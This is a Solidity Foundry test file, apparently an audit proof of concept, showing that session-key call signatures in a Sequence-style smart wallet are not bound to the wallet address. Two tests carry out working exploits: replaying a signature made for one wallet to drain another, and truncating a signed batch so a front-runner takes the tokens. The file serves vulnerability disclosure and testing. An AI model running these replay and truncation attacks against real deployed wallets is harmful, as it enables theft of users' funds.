// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.27;

import { NexusSeqBase } from "./NexusSeqBase.sol";
import { Vm } from "forge-std/Test.sol";

import { Stage1Module } from "src/Stage1Module.sol";
import { SessionManager } from "src/extensions/sessions/SessionManager.sol";
import { Payload } from "src/modules/Payload.sol";
import { Nonce } from "src/modules/Nonce.sol";
import { MockERC20 } from "test/mocks/MockERC20.sol";

/// @notice "push then settle" pattern (as in Uniswap V2 pairs): tokens are sent first, then credited
/// to whoever calls settle(). Only used to show the impact of dropping the second call of a batch.
contract PushPool {

  MockERC20 public immutable token;
  uint256 public reserve;
  mapping(address => uint256) public credit;

  constructor(MockERC20 _token) {
    token = _token;
  }

  function settle(address to) external {
    uint256 bal = token.balanceOf(address(this));
    credit[to] += bal - reserve;
    reserve = bal;
  }

}

/// @notice N-02: explicit/implicit session call signatures are not bound to the wallet.
/// SessionSig.hashCallWithReplayProtection = keccak(chainId, space, nonce, callIdx, hashCall(call))
/// (no wallet address, no verifying contract). A call that a session key signed for wallet W1 can be
/// replayed by anyone on any other wallet W2 that authorised the same session key, as soon as W2's
/// (space, nonce) matches. This breaks the README invariant "a signature intended for one particular
/// Sequence wallet on one network cannot be replayed on a different wallet".
contract NexusSessionCrossWalletReplayTest is NexusSeqBase {

  SessionManager sessionManager;
  MockERC20 token;

  Vm.Wallet sessionKey; // e.g. a dApp / automation backend key granted explicit sessions by many users
  Vm.Wallet owner1;
  Vm.Wallet owner2;
  address identity1 = makeAddr("identity1");
  address identity2 = makeAddr("identity2");
  address merchant1 = makeAddr("merchant-of-wallet-1");

  Stage1Module w1;
  Stage1Module w2;
  bytes sessCfg1;
  bytes sessCfg2;

  function setUp() public {
    _deployCore();
    sessionManager = new SessionManager();
    token = new MockERC20();
    sessionKey = vm.createWallet("session-key");
    owner1 = vm.createWallet("owner1");
    owner2 = vm.createWallet("owner2");

    sessCfg1 = _sessionConfig(sessionKey.addr, address(token), identity1);
    sessCfg2 = _sessionConfig(sessionKey.addr, address(token), identity2);

    w1 = Stage1Module(payable(factory.deploy(address(module), _walletImage(sessCfg1, identity1, owner1.addr))));
    w2 = Stage1Module(payable(factory.deploy(address(module), _walletImage(sessCfg2, identity2, owner2.addr))));

    token.transfer(address(w1), 1000 ether);
    token.transfer(address(w2), 1000 ether);
  }

  // ------------------------------------------------------------------ helpers

  /// one explicit permission node (signer, chainId 0, valueLimit 0, deadline 0, 1 permission: target, 0 rules)
  /// + identity signer node
  function _sessionConfig(address signer, address target, address identity) internal pure returns (bytes memory) {
    bytes memory perm =
      abi.encodePacked(uint8(0x00), signer, uint256(0), uint256(0), uint64(0), uint8(1), target, uint8(0));
    bytes memory id = abi.encodePacked(uint8(0x40), identity);
    return abi.encodePacked(perm, id);
  }

  function _sessionImage(bytes memory cfg, address identity) internal pure returns (bytes32) {
    // leaf for permissions = keccak(uint8(0) ++ node bytes without flag) == keccak(node bytes) because flag == 0
    bytes memory permNode = new bytes(cfg.length - 21);
    for (uint256 i = 0; i < permNode.length; i++) {
      permNode[i] = cfg[i];
    }
    bytes32 permLeaf = keccak256(permNode);
    bytes32 idLeaf = keccak256(abi.encodePacked(uint8(4), identity));
    return _h(permLeaf, idLeaf);
  }

  function _walletImage(bytes memory cfg, address identity, address owner) internal view returns (bytes32) {
    bytes32 root = _h(_leafSapient(address(sessionManager), 1, _sessionImage(cfg, identity)), _leafSigner(owner, 1));
    return _imageHash(root, 1, 0, address(0));
  }

  function _callHash(Payload.Decoded memory d, uint256 idx) internal view returns (bytes32) {
    return keccak256(abi.encodePacked(block.chainid, d.space, d.nonce, idx, Payload.hashCall(d.calls[idx])));
  }

  function _walletSig(bytes memory cfg, address owner, bytes memory callSig) internal view returns (bytes memory) {
    bytes memory sessionSig = abi.encodePacked(uint24(cfg.length), cfg, uint8(0), uint8(0), callSig);
    return abi.encodePacked(
      uint8(0x00), uint8(1), _sapientPart(address(sessionManager), 1, sessionSig), _addressPart(owner, 1)
    );
  }

  // ------------------------------------------------------------------ PoC

  function test_sessionCallSignedForW1_isReplayedOnW2() public {
    // The session key signs ONE call, for wallet 1 only: pay 50 tokens to wallet-1's merchant.
    Payload.Call memory c;
    c.to = address(token);
    c.data = abi.encodeWithSelector(MockERC20.transfer.selector, merchant1, 50 ether);
    c.behaviorOnError = Payload.BEHAVIOR_REVERT_ON_ERROR;
    Payload.Decoded memory d = _decodedSingle(c, 0);

    bytes memory callSig = _sign(sessionKey, _callHash(d, 0));

    // Legit use on wallet 1
    w1.execute(_packSingle(c, 0), _walletSig(sessCfg1, owner1.addr, callSig));
    assertEq(token.balanceOf(merchant1), 50 ether);

    // Anyone copies the session call signature from wallet 1's calldata and wraps it with wallet 2's
    // (public) session configuration. The session key never signed anything for wallet 2.
    address relayer = makeAddr("random-relayer");
    vm.prank(relayer);
    w2.execute(_packSingle(c, 0), _walletSig(sessCfg2, owner2.addr, callSig));

    assertEq(token.balanceOf(address(w2)), 950 ether, "wallet 2 paid without any signature for it");
    assertEq(token.balanceOf(merchant1), 100 ether);
  }


  // ------------------------------------------------------------------ batch truncation (same root cause)

  function _packTwo(Payload.Call memory a, Payload.Call memory b, uint8 nonce) internal pure returns (bytes memory) {
    return abi.encodePacked(
      uint8(0x03), nonce, uint8(2),
      uint8(0x44), a.to, uint24(a.data.length), a.data,
      uint8(0x44), b.to, uint24(b.data.length), b.data
    );
  }

  /// The session key signs a 2-call batch [token.transfer(pool, 100), pool.settle(w1)] for wallet 1.
  /// Because every call is signed on its own (chainId, space, nonce, index, call), a front-runner can
  /// submit only the first call (same nonce), then credit the pushed tokens to himself.
  function test_sessionBatch_canBeTruncatedByAnyone() public {
    PushPool pool = new PushPool(token);
    Vm.Wallet memory sk = vm.createWallet("session-key-2");
    bytes memory perm = abi.encodePacked(
      uint8(0x00), sk.addr, uint256(0), uint256(0), uint64(0), uint8(2),
      address(token), uint8(0), address(pool), uint8(0)
    );
    bytes memory cfg = abi.encodePacked(perm, uint8(0x40), identity1);
    bytes32 sessImage = _h(keccak256(perm), keccak256(abi.encodePacked(uint8(4), identity1)));
    bytes32 root = _h(_leafSapient(address(sessionManager), 1, sessImage), _leafSigner(owner1.addr, 1));
    Stage1Module w = Stage1Module(payable(factory.deploy(address(module), _imageHash(root, 1, 0, address(0)))));
    token.transfer(address(w), 1000 ether);

    Payload.Decoded memory d;
    d.kind = Payload.KIND_TRANSACTIONS;
    d.calls = new Payload.Call[](2);
    d.calls[0].to = address(token);
    d.calls[0].data = abi.encodeWithSelector(MockERC20.transfer.selector, address(pool), 100 ether);
    d.calls[0].behaviorOnError = 1;
    d.calls[1].to = address(pool);
    d.calls[1].data = abi.encodeWithSelector(PushPool.settle.selector, address(w));
    d.calls[1].behaviorOnError = 1;

    bytes memory sig0 = _sign(sk, _callHash(d, 0));
    bytes memory sig1 = _sign(sk, _callHash(d, 1));

    // Signed batch as intended by the session key (2 calls)
    bytes memory fullSessionSig =
      abi.encodePacked(uint24(cfg.length), cfg, uint8(0), uint8(0), sig0, uint8(1), sig1);
    bytes memory fullSig = abi.encodePacked(
      uint8(0x00), uint8(1), _sapientPart(address(sessionManager), 1, fullSessionSig), _addressPart(owner1.addr, 1)
    );

    // Front-runner rebuilds a 1-call payload with the first call and its signature only
    bytes memory truncSessionSig = abi.encodePacked(uint24(cfg.length), cfg, uint8(0), uint8(0), sig0);
    bytes memory truncSig = abi.encodePacked(
      uint8(0x00), uint8(1), _sapientPart(address(sessionManager), 1, truncSessionSig), _addressPart(owner1.addr, 1)
    );
    // control: without interference the full batch is valid and credits the wallet
    uint256 snap = vm.snapshotState();
    w.execute(_packTwo(d.calls[0], d.calls[1], 0), fullSig);
    assertEq(pool.credit(address(w)), 100 ether);
    vm.revertToState(snap);

    address frontRunner = makeAddr("front-runner");
    vm.startPrank(frontRunner);
    w.execute(_packSingle(d.calls[0], 0), truncSig);
    pool.settle(frontRunner);
    vm.stopPrank();

    assertEq(pool.credit(frontRunner), 100 ether, "front-runner credited with the wallet's tokens");
    assertEq(pool.credit(address(w)), 0);

    // The real batch can no longer run (nonce consumed)
    vm.expectRevert(abi.encodeWithSelector(Nonce.BadNonce.selector, uint256(0), uint256(0), uint256(1)));
    w.execute(_packTwo(d.calls[0], d.calls[1], 0), fullSig);
  }

}
